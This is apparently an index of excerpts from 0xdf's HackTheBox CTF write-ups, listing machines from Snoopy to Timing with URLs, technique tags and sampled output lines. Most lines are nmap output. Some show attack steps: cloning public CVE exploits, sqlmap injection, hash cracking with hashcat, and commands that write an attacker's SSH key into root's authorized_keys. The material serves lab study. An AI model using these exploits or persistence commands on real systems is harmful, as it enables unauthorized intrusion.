  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-10-06 19:51 GMT Daylight Time`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-10-06 19:53 GMT Daylight Time`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 15.73 seconds`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`
  - `Nmap done: 1 IP address (1 host up) scanned in 51.58 seconds`
  - `Gobuster v2.0.1 OJ Reeves (@TheColonial)`
  - `2019/10/07 01:37:34 Starting gobuster`

## Snoopy
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/09/23/htb-snoopy.html
- Techniques indexées : ubuntu, linux, bind, dns, feroxbuster, ffuf, subdomain, mattermost
  - `Initialized empty Git repository in /dev/shm/ssh/.git/`
  - `git clone https://github.com/nokn0wthing/CVE-2023-20052.git`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-05-09 13:13 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-05-09 13:18 EDT`
  - `It could be not vulnerable, or there could be some filtering to bypass. I’ll use an LFI wordlist to check a lot at once with`
  - `/opt/SecLists/Fuzzing/LFI/LFI-Jhaddix.txt`
  - `:: Wordlist : FUZZ: /opt/SecLists/Fuzzing/LFI/LFI-Jhaddix.txt`
  - `/cowrie/cowrie-env/lib/python3.9/site-packages/twisted/conch/ssh/transport.py:97: CryptographyDeprecationWarning: Blowfish has been deprecated`

## Soccer
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/06/10/htb-soccer.html
- Techniques indexées : ffuf, subdomain, ferobuster, express, ubuntu, tiny-file-manager, default-creds, upload
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-06-04 13:32 EDT`
  - `I’ll use the “Upload” button, and it offers a way to upload:`
  - `] wrong modification time of '/usr/share/sqlmap/sqlmap.py'`
  - `- Increase to the most aggressive to find the boolean injection (without this it just finds a time-based injection, which is really slow).`
  - `sqlmap identified the following injection point(s) with a total of 373 HTTP(s) requests:`
  - `finds two open TCP ports, SSH (22), HTTP (80), and something HTTPish (9091):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`

## Socket
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/07/15/htb-socket.html
- Techniques indexées : ffuf, qrcode, python, ubuntu, flask, websocket, python-websockets, pyinstaller
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-03-27 13:52 EDT`
  - `Both binaries have a lot of strings that mention “Python” or “Py” and each has a line mentioning PyInstaller:`
  - `crackmapexec ssh <IP> -u usernames -p denjanjade122566`
  - `repo to have lots of Python versions on my box. You could also easily do this with Docker containers.`
  - `. This is compiled Python byte-code. To get it back to ASCII Python, I would typically use`
  - `# Decompiled from: Python 3.10.6 (main, Mar 10 2023, 10:55:28) [GCC 11.3.0]`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `Nmap scan report for <IP>`

## SolarLab
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/09/21/htb-solarlab.html
- Techniques indexées : windows, flask, feroxbuster, netexec, password-spray, ffuf, reportlab, cve-2023-33733
  - `from vsociety_ shows all about this vulnerability including how to, exploit the path traversal to create a new admin user, and using that to install a plugin and get RCE.`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-05-17 14:54 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-05-17 14:55 EDT`
  - `Searching for “reportlab exploit” turns up information about CVE-2023-33733, a remote code execution vulnerability in ReportLab:`
  - `in the second link that shows Python code to exploit the`
  - `A-->D(<a href='#shrink-payload'>Shrink Payload</a>);`
  - `I originally found the creds for the OpenFire user, while the author intended for me to exploit CVE-2023-32315 and write a plugin. I’ll show both.`
  - `I’ll start by getting a cookie and CSRF token from`

## SolidState
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/04/30/htb-solidstate.html
- Techniques indexées : james, pop3, smtp, bash-completion, ssh, rbash, credentials, directory-traversal
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-04-23 21:43 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-04-23 21:48 EDT`
  - `identified this as version 2.3.2, and there’s a match on an RCE exploit:`
  - `I believe the intended path was to take advantage of the James 2.3.2 exploit, which I’ll show now. First, I’ll take a look at the exploit from`
  - `worked, where as others didn’t. When using the Python script, several payloads worked. That seems to have to do with the way the Python script can add`
  - `It bugged me a little bit that when I connected SSH as mindy, the SSH shell just hung while I worked on my`
  - `shows six open TCP ports, SSH (22), SMTP (25), HTTP (80), POP3 (110), NNTP (119), and James admin (4555):`
  - `scans/nmap-alltcp <IP>`

## soulmate
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2026/02/14/htb-soulmate.html
- Techniques indexées : ubuntu, ffuf, subdomain, php, crush-ftp, feroxbuster, cve-2025-31161, cve-2025-54309
  - `git clone https://github.com/0xgh057r3c0n/CVE-2025-31161.git Cloning into`
  - `CVE-2025-31161 - CrushFTP User Creation Authentication Bypass Exploit`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-02-12 17:36 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-02-12 17:37 UTC`
  - `Exploit CVE-2025-31161 to create a new account`
  - `field in the cookie and in the payload match the last four characters of the`
  - `git clone https://github.com/whisperer1290/CVE-2025-54309__Enhanced_exploit.git`
  - `║ CrushFTP CVE-2025-54309 Exploit ║`

## Spectra
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/06/26/htb-spectra.html
- Techniques indexées : chromeos, nano, wordpress, wpscan, wordpress-plugin, credentials, password-reuse, autologon-credentials
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-02-27 22:31 EST`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-02-27 22:32 EST`
  - `wpscan --url http://spectra.htb/main -e ap,t,tt,u --api-token $WPSCAN_API`
  - `crackmapexec ssh <IP>`
  - `found three open TCP ports, SSH (22), HTTP (80), and MySQL (3306):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`

## Spider
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/10/23/htb-spider.html
- Techniques indexées : flask, python, flask-cookie, payloadsallthethings, ssti, jinja2, injection, sqli
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-05-17 10:21 EDT`
  - `The Cookie is interesting. It looks kind of like a JWT, but it isn’t. However, pasting it into a`
  - `If I had some idea that the cookie values might be vulnable to SQL injection before I wrote the proxy, I could just use the`
  - `custom injection marker ('*') found in option '--headers/--user-agent/--referer/--cookie'. Do you want to process it? [Y/n/q] Y`
  - `you provided a HTTP Cookie header value, while target URL provides its own cookies within HTTP Set-Cookie header which intersect with yours. Do you wa`
  - `sqlmap identified the following injection point(s) with a total of 74 HTTP(s) requests:`
  - `Some initial testing doesn’t show any SQLi vulns. When I try a SSTI payload, it gives a very specific error message:`
  - `Given the WAF, it seems like SSTI is the way to go. In reading about SSTI filter bypasses, I found`

## Spooktrol
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/10/26/htb-spooktrol.html
- Techniques indexées : api, fastapi, python, feroxbuster, reverse-engineering, wireshark, ghidra, burp
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2021-10-26 12:48 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2021-10-26 12:49 EDT`
  - `(which Burp continues to change to a file upload). I wonder if the C2 controller needs the`
  - `The auth check is just making sure that the cookie is divisible by 42! That’s enough information to skip the Burp redirection and create a PUT request that uploads files.`
  - `found three open TCP ports, two SSH (22, 2222) and HTTP (80):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`

## Squashed
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/11/21/htb-squashed.html
- Techniques indexées : feroxbuster, nfs, showmount, x11, xauthority, webshell, screenshare, keepass
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-11-11 19:50 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-11-11 19:51 UTC`
  - `MIT-magic-cookie-1: Generating 128bit of key (“cookie”), storing it in ~/.Xauthority (or where XAUTHORITY envvar points to). The client sends it to server`
  - `finds eight open TCP ports, SSH (22), HTTP (80), RPC (111), NFS (2049), and four high ports supporting RPC:`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 7.48 seconds`
  - `22/tcp open ssh OpenSSH 8.2p1 Ubuntu 4ubuntu0.5 (Ubuntu Linux; protocol 2.0)`

## Stacked
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/03/19/htb-stacked.html
- Techniques indexées : localstack, feroxbuster, wfuzz, vhosts, docker, docker-compose, xss, burp
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-03-16 17:35 UTC`
  - `/var/run/docker.sock:/var/run/docker.sock"`
  - `I’ll kick the form submission request over to Burp Repeater and set the referrer header to the XSS payload:`
  - `Error response from daemon: Get https://registry-1.docker.io/v2/: dial tcp: lookup registry-1.docker.io: Temporary failure in name resolution`
  - `WARNING: Error loading config file:/root/.docker/config.json - stat /root/.docker/config.json: permission denied`
  - `could not read CA certificate "/root/.docker/ca.pem": open /root/.docker/ca.pem: permission denied`
  - `finds three open TCP ports, SSH (22), HTTP (80), and a service`
  - `identifies as Docker (2376):`

## Static
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/12/18/htb-static.html
- Techniques indexées : feroxbuster, vpn, openvpn, totp, fixgz, oathtool, ntp, ntpdate
  - `python3 /opt/CVE-2019-11043/exploit.py`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-07-24 14:41 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-07-24 14:44 EDT`
  - `Ubuntu 18.04 Bionic. Anytime there are two SSH listeners, especially of different OS versions, my first thought is Docker containers.`
  - `git clone https://github.com/yonjar/fixgz.git`
  - `For this kind of time-based token to work, the target computer and my computer need to have the same time. So if there’s a skew between the two clocks, the token won’t work.`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-08-02 16:16 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-08-02 16:17 EDT`

## SteamCloud
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/02/14/htb-steamcloud.html
- Techniques indexées : uni-ctf, kubernetes, minikube, kubectl, kubeletctl, container
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-02-13 15:22 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-02-13 15:25 EST`
  - `"echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIDIK/xSi58QvP1UqH+nBwpD1WQ7IaxiVdTpsg5U19G3d nobody@nothing' >> /mnt/root/.ssh/authorized_keys"`
  - `'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIDIK/xSi58QvP1UqH nBwpD1WQ7IaxiVdTpsg5U19G3d nobody@nothing' >> /mnt/root/.ssh/authorized_keys`
  - `found seven open TCP ports, SSH (22), Kubernetes (2379, 2380, and 8443), and InfluxDB (10249, 10250, and 10256):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`

## Stocker
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/06/24/htb-stocker.html
- Techniques indexées : ubuntu, ffuf, subdomain, feroxbuster, burp, burp-repeater, chatgpt, express
  - `It seems I have a session cookie before the login attempt, and no new cookie is set, so the successful auth must be associated with that same cookie. I’ll visit`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-06-12 06:11 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-06-12 06:12 EDT`
  - `To check for a NoSQL injection auth bypass, I’ll first picture what the query on the server might look like. In fact, I’ll ask ChatGPT to imagine one for me:`
  - `But then it will fail because the user’s password hash will almost certainly not match the password I submitted, and there’s no injection opportunity there.`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`

## Store
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/10/30/htb-store.html
- Techniques indexées : vulnlab, cyberchef, upload, feroxbuster, xor-encryption, directory-traversal, file-read, node
  - `To check for directory traversal, I’ll use a “LFI” (though not really LFI) wordlist from`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-10-28 03:15 UTC`
  - `Python 3.12.3 (main, Aug 14 2025, 17:47:21) [GCC 13.3.0] on linux`
  - `/opt/SecLists/Fuzzing/LFI/LFI-Jhaddix.txt`
  - `📖 Wordlist │ /opt/SecLists/Fuzzing/LFI/LFI-Jhaddix.txt`
  - `If it is XORed with the same keystream, I can decrypt it. I’ll grab the base64-encoded version from the link in the HTML response, and drop that into Python:`
  - `I’ll write a Python script that takes an absolute path on the target, reads the encrypted file using the directory traversal, decrypts it, and prints it:`
  - `netexec ssh <IP>`

## Stratosphere
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2018/09/01/htb-stratosphere.html
- Techniques indexées : python, struts, cve-2017-9805, cve-2017-5638, mkfifo-shell, forward-shell
  - `It is unusual to see python mapped to python3 by default. Let’s think about functions that are different in python2 and python3, like`
  - `nmap shows ssh, web (80), and http-proxy running on 8080:`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-05-01 09:48 EDT`
  - `python cve-2017-5638.py http://<IP>/Monitoring/example/Welcome.action`
  - `Well that failed. There is a wildcard in the sudo string. Look at the python’s available:`
  - `lrwxrwxrwx 1 root root 16 Feb 11 19:46 /usr/bin/python -> /usr/bin/python3`
  - `lrwxrwxrwx 1 root root 9 Jan 20 2017 /usr/bin/python3 -> python3.5`
  - `nmap/alltcp <IP>`

## StreamIO
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/09/17/htb-streamio.html
- Techniques indexées : windows, domain-controller, php, wfuzz, vhosts, crackmapexec, feroxbuster, sqli
  - `was vulnerable to SQL injection because it’s a time-based blind injection. Sending the login request to Repeater in Burp, I’ll set my username to do a sleep (which uses`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-09-12 17:25 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-09-12 17:26 UTC`
  - `sudo responder -I tun0`
  - `opt/hashcat-6.2.5/hashcat.bin user-passwords /usr/share/wordlists/rockyou.txt`
  - `opt/hashcat-6.2.5/hashcat.bin user-passwords-backup /usr/share/wordlists/rockyou.txt`
  - `bloodhound-python`
  - `sqlmap identified the following injection point(s) with a total of 66 HTTP(s) requests:`

## Strutted
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/01/28/htb-strutted.html
- Techniques indexées : upload, java, struts, docker, dockerfile, tomcat, cve-2024-53677, burp
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-01-25 06:36 EST`
  - `python CVE-2024-53677.py`
  - `It wouldn’t be too hard to update this script to work on Strutted, but I’ll exploit it in Burp Repeater.`
  - `To exploit CVE-2024-53677, I’ll add another parameter:`
  - `folder. That’s because the first parameter name is “upload” and not “Upload”, so it isn’t passed to the OGNL interceptor. On updating that, it works:`
  - `I’ll use a Python webserver to host this file, and upload it using`
  - `, it didn’t work. For example, if I upload the same webshell to both`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`

## Sunday
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2018/09/29/htb-sunday.html
- Techniques indexées : finger, hashcat, sudo, wget, shadow, sudoers, gtfobins, arbitrary-write
  - `Here’s how I did it, with SimpleHTTPServer in the top window, then sammy SSH, then sunny SSH, and then nc listener to catch root shell:`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-05-03 11:08 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-05-03 11:11 EDT`
  - `Starting finger-user-enum v1.0 ( http://pentestmonkey.net/tools/finger-user-enum )`
  - `In enumerating as sammy, I see that sammy can sudo wget without password (either in`
  - `nmap/alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 140.89 seconds`

## Support
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/12/17/htb-support.html
- Techniques indexées : ldapsearch, crackmapexec, smbclient, dotnet, wireshark, reverse-engineering, dnspy, bloodhound
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-12-14 20:52 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-12-14 21:05 UTC`
  - `Whenever I find creds on Windows, I’ll run Bloodhound. Since I don’t have a shell, I’ll use the Python version:`
  - `bloodhound-python`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.55 seconds`
  - `1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## Surveillance
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/04/20/htb-surveillance.html
- Techniques indexées : ubuntu, feroxbuster, craftcms, cve-2023-41892, arbitrary-object-instantiation, image-magick, hashcat, zoneminder
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-04-17 14:33 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-04-17 14:35 EDT`
  - `. The exploit there is to upload a Magick Scripting Language (MSL) file, and then reference it with PHP’s ImageMagick to get arbitrary file write.`
  - `Now that I can upload, I’ll use the same trick as Intentions to write a webshell using an MSL file:`
  - `hashcat ./admin-sha256.hash /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt`
  - `The following 8 hash-modes match the structure of your input hash:`
  - `Please specify the hash-mode with -m [hash-mode].`
  - `To exploit this, I’ll need to get a CSRF token from the index page:`

## SwagShop
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/09/28/htb-swagshop.html
- Techniques indexées : magento, gobuster, deserialization, webshell, sudo, oscp-like-v2, oscp-like-v1
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-05-11 15:14 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-05-11 15:15 EDT`
  - `” exploit to add an admin user. I’ll download the python script and run it:`
  - `RCE #1 - PHP Object Injection`
  - `After looking through these, the authenticated RCE python script looked the most interesting.`
  - `file, and I have RCE through a webshell:`
  - `shows ssh (tcp 22) and http (tcp 80):`
  - `scans/nmap-alltcp <IP>`

## Tabby
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/11/07/htb-tabby.html
- Techniques indexées : lfi, php, gobuster, tomcat, host-manager, tomcat-manager, war, msfvenom
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-06-22 15:38 EDT`
  - `Upload Payload`
  - `to send the payload. I’ll need to give it the application path (url), and send the payload using an HTTP PUT request. In`
  - `must use a trailing / on the last directory to really prove to Curl that there is no file name or curl will think that your last directory name is the remote`
  - `john 16162020_backup.zip.john`
  - `I’ll upload this to Tabby by running a Python webserver on my host (`
  - `The main function handles loading the next stage. Because I build my payload with the unstaged payload`
  - `found three open TCP ports, SSH (22), HTTP Apache (80), and HTTP Tomcat (8080):`

## Talkative
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/08/27/htb-talkative.html
- Techniques indexées : wfuzz, jamovi, bolt-cms, feroxbuster, rocket-chat, r-lang, docker, webhook
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-08-22 16:46 UTC`
  - `is a Python-based web framework designed to work within the Python asynchronous methods.`
  - `My first thought is to SSH to the host machine, which is likely <IP>. SSH was filtered from the outside, but maybe from the container it’ll work. Unfortunately,`
  - `wget <IP>/nmap`
  - `Starting Nmap 6.49BETA1 ( http://nmap.org ) at 2022-08-22 20:15 UTC`
  - `Nmap scan report for talkative.htb (<IP>)`
  - `22/tcp filtered ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 6.93 seconds`

## Tally
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/04/11/htb-tally.html
- Techniques indexées : windows, sharepoint, mssql, keepass, hashcat, kpcli, crackmapexec, smbclient
  - `/opt/hashcat-6.2.5/hashcat.bin tim.kdbx.hash`
  - `From an interactive process, I’ll try the exploit again. I’ll upload the 32-bit version of the exploit that calls`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-04-09 10:54 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-04-09 11:02 UTC`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`
  - `File "/usr/local/lib/python3.8/dist-packages/impacket/tds.py", line 920, in login`
  - `File "/usr/local/lib/python3.8/dist-packages/OpenSSL/SSL.py", line 1894, in do_handshake`
  - `File "/usr/local/lib/python3.8/dist-packages/OpenSSL/SSL.py", line 1632, in _raise_ssl_error`

## TartarSauce
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2018/10/20/htb-tartarsauce.html
- Techniques indexées : wordpress, wpscan, php, webshell, rfi, sudo, tar, pspy
  - `The RCE (44621) requires access as a user who can upload. The Arbitrary File Upload (43348) requires a user who can edit. So does the XSS (44502).`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-05-22 12:21 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-05-22 12:25 EDT`
  - `nmap/alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 26.34 seconds`
  - `nmap/initial <IP>`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## Teacher
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/04/20/htb-teacher.html
- Techniques indexées : debian, stretch, gobuster, skipfish, hydra, python, cve-2018-1133, crackstation
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-12-03 17:05 EST`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-12-03 17:07 EST`
  - `nmap/alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 6.56 seconds`
  - `nmap/alludp <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 73.22 seconds`
  - `nmap/scripts <IP>`

## Ten
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/07/24/htb-ten.html
- Techniques indexées : vulnlab, ubuntu, apache, feroxbuster, ffuf, subdomain, webdb, directory-traversal
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-07-22 03:29 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-07-22 03:30 UTC`
  - `CustomLog "|$cp /home/tyrell/.ssh/authorized_keys /root/.ssh/authorized_keys" common`
  - `finds three open TCP ports, FTI (21), SSH (22) and HTTP (80):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh OpenSSH 8.9p1 Ubuntu 3ubuntu0.13 (Ubuntu Linux; protocol 2.0)`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`
  - `Nmap done: 1 IP address (1 host up) scanned in 54.64 seconds`

## Tenet
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/06/12/htb-tenet.html
- Techniques indexées : gobuster, vhosts, wordpress, wpscan, php, deserialization, php-deserialization, webshell
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2021-01-19 11:15 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2021-01-19 11:16 EST`
  - `wpscan --url http://tenet.htb -e ap,t,tt,u --api-token $WPSCAN_API`
  - `To go from webshell to shell, I’ll trigger the webshell with the following reverse shell:`
  - `found two open TCP ports, SSH (22) and HTTP (80):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`

## Tentacle
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/06/19/htb-tentacle.html
- Techniques indexées : dig, dns, dnsenum, vhosts, kerbrute, kerberos, ntpdate, squid
  - `, CVE-2020-7247. It’s a Python script, but looking at it, it looks like a simple command injection in the`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-06-05 16:39 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-06-05 16:57 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-06-06 06:46 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-06-05 16:59 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-06-08 17:06 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-06-06 10:26 EDT`
  - `john j.nakazawa.hash`

## Tenten
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/07/14/htb-tenten.html
- Techniques indexées : wordpress, wpscan, gobuster, wp-job-manager, cve-2015-6668, python, steganography, steghide
  - `Loaded 1 password hash (SSH [RSA/DSA/EC/OPENSSH (SSH private keys) 32/64])`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-07-13 17:38 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-07-13 17:39 UTC`
  - `wpscan --url http://<IP> -e ap,t,tt,u --api-token $WPVULNDV_API_KEY`
  - `john id_rsa.john`
  - `found two open TCP ports, SSH (22) and HTTP (80):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`

## TheFrizz
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/08/23/htb-thefrizz.html
- Techniques indexées : windows, active-directory, domain-controller, netexec, netexec-hosts, gibbon, ferobxbuster, cve-2023-45878
  - `I’ll create a new base64-encoded payload that is a PHP webshell:`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-03-07 20:10 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-03-07 20:11 UTC`
  - `hashcat f.frizzle.hash /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt`
  - `The following 12 hash-modes match the structure of your input hash:`
  - `Please specify the hash-mode with -m [hash-mode].`
  - `netexec ssh frizzdc.frizz.htb`
  - `Nmap scan report for <IP>`

## TheNotebook
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/07/31/htb-thenotebook.html
- Techniques indexées : feroxbuster, jwt, jwt-io, upload, webshell, cve-2019-5736, runc, docker
  - `mkdir -p /root/.ssh && echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIDIK/xSi58QvP1UqH+nBwpD1WQ7IaxiVdTpsg5U19G3d nobody@nothing' > /root/.ssh/authorized_keys"`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-07-21 17:20 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-07-21 17:24 EDT`
  - `cookie looks like a JWT. I’ll throw it into`
  - `I’ll generate a JWT token that uses my private key:`
  - `Because the note said that PHP files were being executed, I’ll upload a simple PHP webshell:`
  - `I’ll want two shells on TheNotebook as noah, which is easy with SSH. In the first, I’ll drop into the container and upload the binary:`
  - `wget <IP>/cve-2019-5673`

## Time
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/04/03/htb-time.html
- Techniques indexées : cve-2019-12384, java, deserialization, json-deserialization, sql, linpeas, systemd, short-lived-shells
  - `'\nmkdir -p /root/.ssh\necho "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIDIK/xSi58QvP1UqH+nBwpD1WQ7IaxiVdTpsg5U19G3d nobody@nothing" >> /root/.ssh/authorized_keys'`
  - `vP1UqH+nBwpD1WQ7IaxiVdTpsg5U19G3d nobody@nothing" >> /root/.ssh/authorized_keys' | sudo nc -lnvp 443`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-02-09 15:00 EST`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-02-09 15:01 EST`
  - `'mkdir -p /root/.ssh && echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIDIK/xSi58Q`
  - `found two open TCP ports, SSH (22) and HTTP (80):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`

## Timelapse
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/08/20/htb-timelapse.html
- Techniques indexées : windows, active-directory, crackmapexec, smbclient, laps, zip2john, john, pfx2john
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-06-30 12:40 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-06-30 12:43 UTC`
  - `-H, --hash HASH NTHash`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.51 seconds`
  - `1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`
  - `Nmap done: 1 IP address (1 host up) scanned in 305.43 seconds`

## Timing
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/06/04/htb-timing.html
- Techniques indexées : php, feroxbuster, wfuzz, lfi, directory-traversal, source-code, side-channel, timing
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-05-31 20:00 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-05-31 20:01 UTC`
  - `To check for directory traversal, I’ll try a payload like`
  - `Upload Webshell`
  - `I’ll upload a webshell with a`
  - `Visiting it directly isn’t triggering the PHP handler to run it as code, but rather it’s handling it as an image. I can get execution through this webshell using the LFI:`
  - `I’ll take a hash of the file and search that hash in VirusTotal:`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`

## Titanic
